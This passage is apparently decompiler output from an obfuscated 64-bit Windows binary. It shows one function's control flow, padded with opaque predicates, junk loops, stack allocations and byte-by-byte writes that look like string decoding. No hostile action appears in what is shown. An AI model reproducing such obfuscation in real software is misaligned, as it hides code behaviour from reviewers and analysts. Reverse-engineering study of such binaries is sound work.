      puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x49;
      puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x77;
      uVar35 = CONCAT44(uVar14,uVar14);
      *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x140041cbd;
      lVar19 = FUN_1400a69b0();
      puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
      *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
    }
  }
  plVar40 = local_1d8;
  local_60 = (int)&local_60 + 0x5f231497;
  if (iVar28 == 0) {
    uVar14 = local_44 ^ (uint)&local_45 ^ 0xc28e8296;
    uStack_b4 = ((uVar14 * 0x63b88180 ^ uVar14 * -0x67388efd >> 0xd) >> 0x10 & 1) == 0;
    if (!(bool)uStack_b4) {
      uVar14 = 0;
      do {
        uVar14 = uVar14 + 1;
      } while (uVar14 < ((uint)&local_45 & 3) + 1);
      uVar14 = local_54 + 0x5e243c96 ^ 0xd5c370f0;
      uVar23 = local_54 + 0x5e243c96 ^ 0xd5c370f0;
      if ((uVar14 * 0x3a633800 | uVar14 * -0x7418b399 >> 0x15) !=
          (uVar23 * 0x3a633800 | uVar23 * -0x7418b399 >> 0x15)) {
        puStack_2e0 = &LAB_140041f3c;
      }
    }
    local_58 = (int)&local_58 + 0xe1a794eb;
    if (local_1d8 == (longlong *)0x0) {
      if ((((local_44 ^ (uint)&local_45) + 0x6fe42821 ^ 0x420206f5) * 0x3176a800 >> 0xb & 1) != 0) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uStack_c0 = 0;
      }
      local_64 = (int)&local_64 + 0xa092ce35;
      local_1cc = -0x7ff8fff2;
    }
    else {
      local_68 = (int)&local_68 + 0xd6721a9f;
      puStack_270 = &LAB_14004207c;
      if ((((local_44 ^ (uint)&local_45) + 0xae80b1c7 ^ 0x74ea8c0a) * 0x51ee6800 >> 0x11 & 1) != 0)
      {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uStack_c8 = 0;
      }
      uVar14 = local_4c + 0x84a2e0ed ^ 0xd207d3e1;
      uVar23 = local_4c + 0x84a2e0ed ^ 0xd207d3e1;
      bVar45 = (uVar14 * 0x29986800 | uVar14 * 0x56a5330d >> 0x15) ==
               (uVar23 * 0x29986800 | uVar23 * 0x56a5330d >> 0x15);
      uVar14 = local_4c + 0x3dc834cb ^ 0x27c32a2d;
      uVar23 = local_4c + 0x3dc834cb ^ 0x27c32a2d;
      if ((((local_4c ^ (uint)&local_45) + 0x3c7f6338 ^ 0x9d901) * -0x4a2e3800 >> 0x1d & 1) == 0) {
        bVar45 = bVar45 && (uVar14 * 0x58f73800 | uVar14 * 0x1a0b1ee7 >> 0x15) ==
                           (uVar23 * 0x58f73800 | uVar23 * 0x1a0b1ee7 >> 0x15);
      }
      uVar14 = local_4c ^ 0x49bbf90b;
      uVar23 = local_4c ^ 0x49bbf90b;
      uVar43 = local_4c + 0x577e8f36 ^ 0x64dc2154;
      uVar38 = local_4c + 0x577e8f36 ^ 0x64dc2154;
      puVar31 = puVar32;
      if (!(bool)((bVar45 | uVar14 + 0xdeb42bfb + (uVar14 ^ uVar14 + 0xdeb42bfb) * -0x214bd405 ==
                            uVar23 + 0xdeb42bfc + (uVar23 ^ uVar23 + 0xdeb42bfb) * -0x214bd405) &
                 (bVar45 | (uVar43 * 0x15731800 | uVar43 * 0x33a2ae63 >> 0x15) ==
                           (uVar38 * 0x15731800 | uVar38 * 0x33a2ae63 >> 0x15)))) {
        *(undefined8 *)(puVar32 + -8) = 0x1400422dd;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar32 + lVar16);
        *(undefined8 *)(puVar32 + lVar16 + -8) = 0x1400422ed;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
        *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x1400422fd;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0x979e85f0;
        uVar14 = (*puVar24 ^ 0x6d42b13f) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar32[lVar18 + lVar17 + lVar16] = 0x60;
        puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x2c;
        puVar32[lVar18 + lVar17 + lVar16 + 2] = 0x4d;
        puVar32[lVar18 + lVar17 + lVar16 + 3] = 8;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140042357;
        lVar19 = FUN_1400a69b0();
        puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
      uVar14 = local_44 ^ (uint)&local_45 ^ 0xfe2698f6;
      uVar23 = uVar14 + 0x9af391f2;
      uStack_cc = (uVar23 + (uVar14 ^ uVar23) * -0x650c6e0d >> 8 & 1) == 0;
      if (!(bool)uStack_cc) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uStack_d0 = 0;
      }
      uVar38 = (uint)&local_45;
      uVar14 = local_4c ^ uVar38 ^ 0x879a7ad9;
      uVar23 = DAT_1400c3820 + (uVar14 * 0x6c28f880 ^ uVar14 * 0x32d851f1 >> 0xd);
      bVar22 = (byte)DAT_1400c3820 ^ (byte)&local_45;
      bVar21 = bVar22 & 0x1f;
      bVar22 = bVar22 & 0x1f;
      bVar45 = (ulonglong)
               (((local_4c << bVar21 | local_4c >> 0x20 - bVar21) ^ local_4c >> 0xd) * 0x49900205) %
               0xffd == (ulonglong)
                        (((local_4c << bVar22 | local_4c >> 0x20 - bVar22) ^ local_4c >> 0xd) *
                        0xd4592e3) % 0xffd;
      uVar14 = local_4c + 0xbdf90348 ^ 0x7b3fc67d;
      uVar43 = local_4c + 0xbdf90348 ^ 0x7b3fc67d;
      uVar38 = (local_4c ^ uVar38 ^ 0xa52c78d2) * -0x38d5bb4f;
      if (((uVar38 >> 0x16 ^ uVar38 >> 2) & 1) == 0) {
        bVar45 = bVar45 && (uVar14 * 0x3629a800 | uVar14 * -0x39393acb >> 0x15) ==
                           (uVar43 * 0x3629a800 | uVar43 * -0x39393acb >> 0x15);
      }
      puVar32 = puVar31;
      DAT_1400c3820 = uVar23;
      if (!(bool)((bVar45 | ((local_4c ^ 0x8c71a6c1) * 0x4310c80 ^
                            (local_4c ^ 0x8c71a6c1) * -0x49f79de7 >> 0xd) ==
                            ((local_4c ^ 0x8c71a6c1) * 0x4310c80 ^
                            (local_4c ^ 0x8c71a6c1) * -0x49f79de7 >> 0xd) + 1) &
                 (bVar45 | ((local_4c ^ 0xf97074d7) * 0x6c997580 ^
                           (local_4c ^ 0xf97074d7) * 0x5cd932eb >> 0xd) ==
                           ((local_4c ^ 0xf97074d7) * 0x6c997580 ^
                           (local_4c ^ 0xf97074d7) * 0x5cd932eb >> 0xd)))) {
        *(undefined8 *)(puVar31 + -8) = 0x1400425fd;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar31 + lVar16);
        *(undefined8 *)(puVar31 + lVar16 + -8) = 0x14004260d;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
        *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x14004261d;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0x492085b;
        uVar14 = (*puVar24 ^ 0xe6d50e65) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar31[lVar18 + lVar17 + lVar16] = 100;
        puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x75;
        puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x6c;
        puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x41;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x140042677;
        lVar19 = FUN_1400a69b0();
        puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
      local_60 = (int)&local_60 + 0xbed8b503;
      uVar23 = (uint)&local_45;
      uVar36 = (ulonglong)&local_45 & 0xffffffff;
      uVar14 = local_4c ^ uVar23 ^ 0xf6fb0f5a;
      iVar28 = DAT_1400c3820 + uVar14 + 0xeac40d0b + (uVar14 ^ uVar14 + 0xeac40d0b) * -0x153bf2f5;
      uVar26 = (ulonglong)DAT_1400c3820 * 0x1b;
      uVar25 = uVar36 * 0x2d + uVar26;
      auVar2._8_8_ = 0;
      auVar2._0_8_ = uVar25;
      uVar27 = (uVar36 * 0x1e) % 0x1fd + (uVar36 * 0xf) % 0x1fd + uVar26 % 0x1fd;
      auVar3._8_8_ = 0;
      auVar3._0_8_ = uVar27;
      bVar45 = uVar25 % 0xfb ==
               ((uVar36 * 0x1e) % 0xfb + (uVar36 * 0xf) % 0xfb + uVar26 % 0xfb) % 0xfb &&
               (((int)uVar25 + SUB164(auVar2 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd ^
                (int)uVar27 + SUB164(auVar3 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU) == 0
      ;
      uVar14 = (local_4c ^ uVar23 ^ 0xae47a67c) * -0x3ab22b69;
      if (((uVar14 >> 0x1f ^ uVar14 >> 0xb) & 1) == 0) {
        bVar45 = bVar45 && ((local_4c ^ 0xcbc6a02b) * 0x7a462680 ^
                           (local_4c ^ 0xcbc6a02b) * -0x3d0b73b3 >> 0xd) ==
                           ((local_4c ^ 0xcbc6a02b) * 0x7a462680 ^
                           (local_4c ^ 0xcbc6a02b) * -0x3d0b73b3 >> 0xd);
      }
      uVar14 = local_4c ^ 0xcdfe1245;
      uVar23 = local_4c ^ 0xcdfe1245;
      puVar31 = puVar32;
      DAT_1400c3820 = iVar28;
      if (!(bool)((bVar45 | ((local_4c ^ 0xcf2e8349) * 0x51118980 ^
                            (local_4c ^ 0xcf2e8349) * -0x675ddced >> 0xd) ==
                            ((local_4c ^ 0xcf2e8349) * 0x51118980 ^
                            (local_4c ^ 0xcf2e8349) * -0x675ddced >> 0xd) + 1) &
                 (bVar45 | uVar14 + 0xd9e8e32a + (uVar14 ^ uVar14 + 0xd9e8e32a) * -0x26171cd5 ==
                           uVar23 + 0xd9e8e32a + (uVar23 ^ uVar23 + 0xd9e8e32a) * -0x26171cd5))) {
        *(undefined8 *)(puVar32 + -8) = 0x14004291f;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        puVar24 = (uint *)(puVar32 + lVar16);
        *(undefined8 *)(puVar32 + lVar16 + -8) = 0x14004292f;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        pdVar29 = (double *)(puVar32 + lVar17 + lVar16);
        *(undefined8 *)(puVar32 + lVar17 + lVar16 + -8) = 0x14004293f;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        *puVar24 = 0xfe6a6da6;
        uVar14 = (*puVar24 ^ 0x2d32670f) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar32[lVar18 + lVar17 + lVar16] = 0x4b;
        puVar32[lVar18 + lVar17 + lVar16 + 1] = 0x53;
        puVar32[lVar18 + lVar17 + lVar16 + 2] = 0;
        puVar32[lVar18 + lVar17 + lVar16 + 3] = 0x7b;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar32 + lVar18 + lVar17 + lVar16 + -8) = 0x140042999;
        lVar19 = FUN_1400a69b0();
        puVar31 = puVar32 + -lVar19 + lVar18 + lVar17 + lVar16;
        *(undefined8 *)(puVar32 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
      }
      puVar32 = puVar31;
      if (((local_44 ^ (uint)&local_45 ^ 0x5d96ca6e) * 0x61514f5b >> 0x12 & 1) != 0) {
        uVar43 = (uint)&local_45;
        uVar14 = local_4c ^ uVar43 ^ 0x789b0dc2;
        iVar28 = DAT_1400c3820 + (uVar14 * 0x7a880680 ^ uVar14 * -0x690aeff3 >> 0xd);
        bVar22 = (byte)DAT_1400c3820 ^ (byte)&local_45;
        bVar21 = bVar22 & 0x1f;
        bVar22 = bVar22 & 0x1f;
        bVar45 = (ulonglong)
                 (((local_4c << bVar21 | local_4c >> 0x20 - bVar21) ^ local_4c >> 0xd) * 0x59c5abb5)
                 % 0xffd ==
                 (ulonglong)
                 (((local_4c << bVar22 | local_4c >> 0x20 - bVar22) ^ local_4c >> 0xd) * -0x727889e5
                 ) % 0xffd;
        uVar14 = local_4c ^ 0x463cbe2b;
        uVar23 = local_4c ^ 0x463cbe2b;
        if (((local_4c ^ uVar43 ^ 0x996) * 0x687d4b3b >> 0xe & 1) == 0) {
          bVar45 = bVar45 && uVar14 + 0xc012e392 + (uVar14 ^ uVar14 + 0xc012e392) * -0x3fed1c6d ==
                             uVar23 + 0xc012e392 + (uVar23 ^ uVar23 + 0xc012e392) * -0x3fed1c6d;
        }
        DAT_1400c3820 = iVar28;
        if (!(bool)((bVar45 | ((local_4c ^ 0x61c7895) * -0x44da6080 ^
                              (local_4c ^ 0x61c7895) * 0x5b764b3f >> 0xd) ==
                              ((local_4c ^ 0x61c7895) * -0x44da6080 ^
                              (local_4c ^ 0x61c7895) * 0x5b764b3f >> 0xd) + 1) &
                   (bVar45 | ((local_4c ^ 0xcdb69cb0) * -0x7cfa0280 ^
                             (local_4c ^ 0xcdb69cb0) * 0x3b060bfb >> 0xd) ==
                             ((local_4c ^ 0xcdb69cb0) * -0x7cfa0280 ^
                             (local_4c ^ 0xcdb69cb0) * 0x3b060bfb >> 0xd)))) {
          *(undefined8 *)(puVar31 + -8) = 0x140042be2;
          lVar16 = FUN_1400a69b0();
          lVar16 = -lVar16;
          puVar24 = (uint *)(puVar31 + lVar16);
          *(undefined8 *)(puVar31 + lVar16 + -8) = 0x140042bf2;
          lVar17 = FUN_1400a69b0();
          lVar17 = -lVar17;
          pdVar29 = (double *)(puVar31 + lVar17 + lVar16);
          *(undefined8 *)(puVar31 + lVar17 + lVar16 + -8) = 0x140042c02;
          lVar18 = FUN_1400a69b0();
          lVar18 = -lVar18;
          *puVar24 = 0xd797c728;
          uVar14 = (*puVar24 ^ 0x419cb23c) * -0x61c8864f;
          uVar14 = uVar14 ^ uVar14 >> 7;
          *pdVar29 = (double)(int)uVar14;
          *puVar24 = (uint)(longlong)*pdVar29;
          puVar31[lVar18 + lVar17 + lVar16] = 0x56;
          puVar31[lVar18 + lVar17 + lVar16 + 1] = 0x4a;
          puVar31[lVar18 + lVar17 + lVar16 + 2] = 0x52;
          puVar31[lVar18 + lVar17 + lVar16 + 3] = 0x25;
          uVar35 = CONCAT44(uVar14,uVar14);
          *(undefined8 *)(puVar31 + lVar18 + lVar17 + lVar16 + -8) = 0x140042c5c;
          lVar19 = FUN_1400a69b0();
          puVar32 = puVar31 + -lVar19 + lVar18 + lVar17 + lVar16;
          *(undefined8 *)(puVar31 + -lVar19 + lVar18 + lVar17 + lVar16) = uVar35;
        }
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uStack_d8 = 0;
      }
      uVar14 = local_44 ^ (uint)&local_45 ^ 0x5b4b8996;
      uVar23 = uVar14 + 0xa779d5e0;
      uStack_dc = (uVar23 + (uVar14 ^ uVar23) * -0x58862a1f >> 0xf & 1) == 0;
      if (!(bool)uStack_dc) {
        puStack_230 = &LAB_140042d88;
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
      }
      local_58 = (int)&local_58 + 0xda858f81;
      lVar16 = *plVar40;
      uVar14 = local_44 ^ (uint)&local_45 ^ 0xeeb8d089;
      uVar23 = uVar14 + 0xb7ce423b;
      uStack_e4 = (uVar23 + (uVar14 ^ uVar23) * -0x4831bdc5 >> 0xf & 1) == 0;
      if (!(bool)uStack_e4) {
        uVar14 = 0;
        do {
          uVar14 = uVar14 + 1;
        } while (uVar14 < ((uint)&local_45 & 3) + 1);
        uStack_e8 = 0;
      }
      uVar38 = (uint)&local_45;
      uVar14 = local_4c ^ uVar38 ^ 0x7babd4ea;
      uVar23 = DAT_1400c3820 + uVar14 + 0x43d5ddda + (uVar14 ^ uVar14 + 0x43d5ddda) * 0x43d5dddb;
      bVar22 = (byte)DAT_1400c3820 ^ (byte)&local_45;
      bVar21 = bVar22 & 0x1f;
      bVar22 = bVar22 & 0x1f;
      bVar45 = (ulonglong)
               (((uVar38 << bVar21 | uVar38 >> 0x20 - bVar21) ^
                (uint)((ulonglong)&local_45 >> 0xd) & 0x7ffff) * -0x7397aa7) % 0xffd ==
               (ulonglong)
               (((uVar38 << bVar22 | uVar38 >> 0x20 - bVar22) ^ uVar38 >> 0xd) * 0x76bc1917) % 0xffd
      ;
      uVar14 = local_4c ^ 0xbe28b604;
      uVar43 = local_4c ^ 0xbe28b604;
      uVar38 = (local_4c ^ uVar38 ^ 0xc5ccc177) * 0x53f332ad;
      if (((uVar38 >> 0x17 ^ uVar38 >> 3) & 1) == 0) {
        bVar45 = bVar45 && uVar14 + 0xd312511f + (uVar14 ^ uVar14 + 0xd312511f) * -0x2cedaee1 ==
                           uVar43 + 0xd312511f + (uVar43 ^ uVar43 + 0xd312511f) * -0x2cedaee1;
      }
      uVar14 = local_4c + 0xac63dd00 ^ 0xf035b144;
      uVar43 = local_4c + 0xac63dd00 ^ 0xf035b144;
      uVar38 = local_4c ^ 0x250bf2c6;
      uVar33 = local_4c ^ 0x250bf2c6;
      puVar31 = puVar32;
      DAT_1400c3820 = uVar23;
      if (!(bool)((bVar45 | (uVar14 * -0x4c9dd800 | uVar14 * 0x5c566c45 >> 0x15) ==
                            (uVar43 * -0x4c9dd800 | uVar43 * 0x5c566c45 >> 0x15) + 1) &
                 (bVar45 | uVar38 + 0x52a56cf + (uVar38 ^ uVar38 + 0x52a56cf) * 0x52a56cf ==
                           uVar33 + 0x52a56cf + (uVar33 ^ uVar33 + 0x52a56cf) * 0x52a56cf))) {
        *(undefined8 *)(puVar32 + -8) = 0x1400430ec;
        lVar17 = FUN_1400a69b0();
        lVar17 = -lVar17;
        puVar24 = (uint *)(puVar32 + lVar17);
        *(undefined8 *)(puVar32 + lVar17 + -8) = 0x1400430fc;
        lVar18 = FUN_1400a69b0();
        lVar18 = -lVar18;
        pdVar29 = (double *)(puVar32 + lVar18 + lVar17);
        *(undefined8 *)(puVar32 + lVar18 + lVar17 + -8) = 0x14004310c;
        lVar19 = FUN_1400a69b0();
        lVar19 = -lVar19;
        *puVar24 = 0x7055c605;
        uVar14 = (*puVar24 ^ 0xd9b1f042) * -0x61c8864f;
        uVar14 = uVar14 ^ uVar14 >> 7;
        *pdVar29 = (double)(int)uVar14;
        *puVar24 = (uint)(longlong)*pdVar29;
        puVar32[lVar19 + lVar18 + lVar17] = 0x2c;
        puVar32[lVar19 + lVar18 + lVar17 + 1] = 3;
        puVar32[lVar19 + lVar18 + lVar17 + 2] = 0x56;
        puVar32[lVar19 + lVar18 + lVar17 + 3] = 0x6e;
        uVar35 = CONCAT44(uVar14,uVar14);
        *(undefined8 *)(puVar32 + lVar19 + lVar18 + lVar17 + -8) = 0x140043166;
        lVar20 = FUN_1400a69b0();
        puVar31 = puVar32 + -lVar20 + lVar19 + lVar18 + lVar17;
        *(undefined8 *)(puVar32 + -lVar20 + lVar19 + lVar18 + lVar17) = uVar35;
      }
      uStack_ec = (((local_44 ^ (uint)&local_45) + 0x14ed7a3e ^ 0x967c4e12) * -0x7d6ecbd3 >> 0x19 &
                  1) == 0;
      if (!(bool)uStack_ec) {
        uVar23 = local_4c * 0x9e37 + 0x8023;
        uVar14 = local_4c * 0x9e37 + 0x8dae;
        bVar45 = ((uVar23 ^ (uVar23 & 0xffff) >> 7) * 0xf301 + 0xf80a & 0xffff) ==
                 ((uVar14 ^ (uVar14 & 0xffff) >> 7) * 0xf301 + 0x92e1 & 0xffff);
        uVar23 = local_4c + 0x72b4fbbf ^ 0x1a8a1a65;
        uVar43 = local_4c + 0x72b4fbbf ^ 0x1a8a1a65;
        uVar14 = (local_4c ^ (uint)&local_45 ^ 0x18ccf705) * -0xdaa6ae9;
        if (((uVar14 >> 0x1e ^ uVar14 >> 10) & 1) == 0) {
          bVar45 = bVar45 && (uVar23 * -0x8f12800 | uVar23 * 0x683ee1db >> 0x15) ==
                             (uVar43 * -0x8f12800 | uVar43 * 0x683ee1db >> 0x15);
        }
        uVar14 = local_4c ^ 0x8a3d55cd;
        uVar23 = local_4c ^ 0x8a3d55cd;
        uVar43 = local_4c ^ 0x9b71bce8;
        uVar38 = local_4c ^ 0x9b71bce8;
        puVar32 = puVar31;
        if (!(bool)((bVar45 | uVar14 + 0xbb2975ab + (uVar14 ^ uVar14 + 0xbb2975ab) * -0x44d68a55 ==
                              uVar23 + 0xbb2975ac + (uVar23 ^ uVar23 + 0xbb2975ab) * -0x44d68a55) &
                   (bVar45 | uVar43 + 0x35ebfa6c + (uVar43 ^ uVar43 + 0x35ebfa6c) * 0x35ebfa6d ==
                             uVar38 + 0x35ebfa6c + (uVar38 ^ uVar38 + 0x35ebfa6c) * 0x35ebfa6d))) {
          *(undefined8 *)(puVar31 + -8) = 0x140043364;
          lVar17 = FUN_1400a69b0();
          lVar17 = -lVar17;
          puVar24 = (uint *)(puVar31 + lVar17);
          *(undefined8 *)(puVar31 + lVar17 + -8) = 0x140043374;
          lVar18 = FUN_1400a69b0();
          lVar18 = -lVar18;
          pdVar29 = (double *)(puVar31 + lVar18 + lVar17);
          *(undefined8 *)(puVar31 + lVar18 + lVar17 + -8) = 0x140043384;
          lVar19 = FUN_1400a69b0();
          lVar19 = -lVar19;
          *puVar24 = 0x977ca617;
          uVar14 = (*puVar24 ^ 0x2802a752) * -0x61c8864f;
          uVar14 = uVar14 ^ uVar14 >> 7;
          *pdVar29 = (double)(int)uVar14;
          *puVar24 = (uint)(longlong)*pdVar29;
          puVar31[lVar19 + lVar18 + lVar17] = 0x11;
          puVar31[lVar19 + lVar18 + lVar17 + 1] = 0x14;
          puVar31[lVar19 + lVar18 + lVar17 + 2] = 9;
          puVar31[lVar19 + lVar18 + lVar17 + 3] = 0x1a;
          uVar35 = CONCAT44(uVar14,uVar14);
          *(undefined8 *)(puVar31 + lVar19 + lVar18 + lVar17 + -8) = 0x1400433de;
          lVar20 = FUN_1400a69b0();
          puVar32 = puVar31 + -lVar20 + lVar19 + lVar18 + lVar17;
          *(undefined8 *)(puVar31 + -lVar20 + lVar19 + lVar18 + lVar17) = uVar35;
        }
        uVar26 = (ulonglong)(((uint)&local_45 & 3) + 1);
        uVar14 = 0;
        do {
          uVar33 = (uint)&local_45;
          uVar23 = local_4c ^ uVar33 ^ 0xc4459f46;
          uVar43 = DAT_1400c3820 + (uVar23 * 0x5bd9e980 ^ uVar23 * -0x1f484c2d >> 0xd);
          bVar21 = (byte)DAT_1400c3820 ^ (byte)&local_45;
          bVar45 = ((ulonglong)
                    ((uVar33 << (bVar21 & 0x1f) | uVar33 >> 0x20 - (bVar21 & 0x1f)) ^
                    (local_4c << (bVar21 & 0x1f) | local_4c >> 0x20 - (bVar21 & 0x1f))) * 0xc9a9c649
                   ) % 0xfff1 ==
                   ((ulonglong)
                    ((uVar33 ^ local_4c) << (bVar21 & 0x1f) |
                    (uVar33 ^ local_4c) >> 0x20 - (bVar21 & 0x1f)) * 0xc9a9c649) % 0xfff1;
          uVar23 = local_4c ^ 0x61950233;
          uVar38 = local_4c ^ 0x61950233;
          if (((local_4c ^ uVar33 ^ 0xa21a) * -0xe71a1bb >> 0xf & 1) == 0) {
            bVar45 = bVar45 && uVar23 + 0x5899524c + (uVar23 ^ uVar23 + 0x5899524c) * 0x5899524d ==
                               uVar38 + 0x5899524c + (uVar38 ^ uVar38 + 0x5899524c) * 0x5899524d;
          }
          uVar23 = local_4c + 0xbb744680 ^ 0xf2558e58;
          uVar38 = local_4c + 0xbb744680 ^ 0xf2558e58;
          uVar33 = local_4c ^ 0x35c9df98;
          uVar34 = local_4c ^ 0x35c9df98;
          puVar30 = puVar32;
          DAT_1400c3820 = uVar43;
          if (!(bool)((bVar45 | (uVar23 * 0xe46c800 | uVar23 * 0x4921c8d9 >> 0x15) ==
                                (uVar38 * 0xe46c800 | uVar38 * 0x4921c8d9 >> 0x15) + 1) &
                     (bVar45 | uVar33 + 0xfc98dd2e + (uVar33 ^ uVar33 + 0xfc98dd2e) * -0x36722d1 ==
                               uVar34 + 0xfc98dd2e + (uVar34 ^ uVar34 + 0xfc98dd2e) * -0x36722d1)))
          {
            *(undefined8 *)(puVar32 + -8) = 0x1400435ed;
            lVar17 = FUN_1400a69b0();
            lVar17 = -lVar17;
            puVar24 = (uint *)(puVar32 + lVar17);
            *(undefined8 *)(puVar32 + lVar17 + -8) = 0x1400435fd;
            lVar18 = FUN_1400a69b0();
            lVar18 = -lVar18;
            pdVar29 = (double *)(puVar32 + lVar18 + lVar17);
            *(undefined8 *)(puVar32 + lVar18 + lVar17 + -8) = 0x14004360d;
            lVar19 = FUN_1400a69b0();
            lVar19 = -lVar19;
            *puVar24 = 0xfaff3e2e;
            uVar23 = (*puVar24 ^ 0x10822010) * -0x61c8864f;
            uVar23 = uVar23 ^ uVar23 >> 7;
            *pdVar29 = (double)(int)uVar23;
            *puVar24 = (uint)(longlong)*pdVar29;
            puVar32[lVar19 + lVar18 + lVar17] = 0x53;
            puVar32[lVar19 + lVar18 + lVar17 + 1] = 0x5d;
            puVar32[lVar19 + lVar18 + lVar17 + 2] = 0x23;
            puVar32[lVar19 + lVar18 + lVar17 + 3] = 0x6b;
            uVar35 = CONCAT44(uVar23,uVar23);
            *(undefined8 *)(puVar32 + lVar19 + lVar18 + lVar17 + -8) = 0x140043667;
            lVar20 = FUN_1400a69b0();
            puVar30 = puVar32 + -lVar20 + lVar19 + lVar18 + lVar17;
            *(undefined8 *)(puVar32 + -lVar20 + lVar19 + lVar18 + lVar17) = uVar35;
          }
          uVar14 = uVar14 + 1;
          uStack_f0 = uVar14 < (uint)uVar26;
          puVar32 = puVar30;
        } while ((bool)uStack_f0);
        uVar14 = (uint)&local_45;
        iVar44 = uVar14 + local_4c;
        iVar15 = uVar14 * uVar14;
        iVar28 = local_4c * local_4c;
        bVar45 = iVar44 * iVar44 * iVar44 * iVar44 * iVar44 ==
                 iVar15 * iVar15 * uVar14 + iVar15 * iVar15 * local_4c * 5 +
                 iVar28 * iVar28 * local_4c + iVar15 * uVar14 * iVar28 * 10 +
                 iVar15 * iVar28 * local_4c * 10 + uVar14 * iVar28 * iVar28 * 5;
        uVar23 = local_4c ^ 0xaddcf3b5;
        uVar43 = local_4c ^ 0xaddcf3b5;
        if ((((local_4c ^ uVar14) + 0x866da04a ^ 0xd9b6b) * 0x1d90800 >> 0x1c & 1) == 0) {
          bVar45 = bVar45 && uVar23 + 0xb798a067 + (uVar23 ^ uVar23 + 0xb798a067) * -0x48675f99 ==
                             uVar43 + 0xb798a067 + (uVar43 ^ uVar43 + 0xb798a067) * -0x48675f99;
        }
        uVar14 = local_4c + 0xfddc3ee7 ^ 0x13db84eb;
        uVar23 = local_4c + 0xfddc3ee7 ^ 0x13db84eb;
        puVar31 = puVar30;
        if (!(bool)((bVar45 | ((local_4c ^ 0x56c6838a) * 0x74479180 ^
                              (local_4c ^ 0x56c6838a) * 0x22e88f23 >> 0xd) ==
                              ((local_4c ^ 0x56c6838a) * 0x74479180 ^
                              (local_4c ^ 0x56c6838a) * 0x22e88f23 >> 0xd) + 1) &
                   (bVar45 | (uVar14 * 0x3dd06800 | uVar14 * -0x11f845f3 >> 0x15) ==
                             (uVar23 * 0x3dd06800 | uVar23 * -0x11f845f3 >> 0x15)))) {
          *(undefined8 *)(puVar30 + -8) = 0x140043889;
          lVar17 = FUN_1400a69b0();
          lVar17 = -lVar17;
          puVar24 = (uint *)(puVar30 + lVar17);
          *(undefined8 *)(puVar30 + lVar17 + -8) = 0x140043899;
          lVar18 = FUN_1400a69b0();
          lVar18 = -lVar18;
          pdVar29 = (double *)(puVar30 + lVar18 + lVar17);
          *(undefined8 *)(puVar30 + lVar18 + lVar17 + -8) = 0x1400438a9;
          lVar19 = FUN_1400a69b0();
          lVar19 = -lVar19;
          *puVar24 = 0x3d4330cc;
          uVar14 = (*puVar24 ^ 0xefc8b2fb) * -0x61c8864f;
          uVar14 = uVar14 ^ uVar14 >> 7;
          *pdVar29 = (double)(int)uVar14;
          *puVar24 = (uint)(longlong)*pdVar29;
          puVar30[lVar19 + lVar18 + lVar17] = 0x53;
          puVar30[lVar19 + lVar18 + lVar17 + 1] = 0x27;
          puVar30[lVar19 + lVar18 + lVar17 + 2] = 0x76;
          puVar30[lVar19 + lVar18 + lVar17 + 3] = 8;
          uVar35 = CONCAT44(uVar14,uVar14);
          *(undefined8 *)(puVar30 + lVar19 + lVar18 + lVar17 + -8) = 0x140043903;
          lVar20 = FUN_1400a69b0();
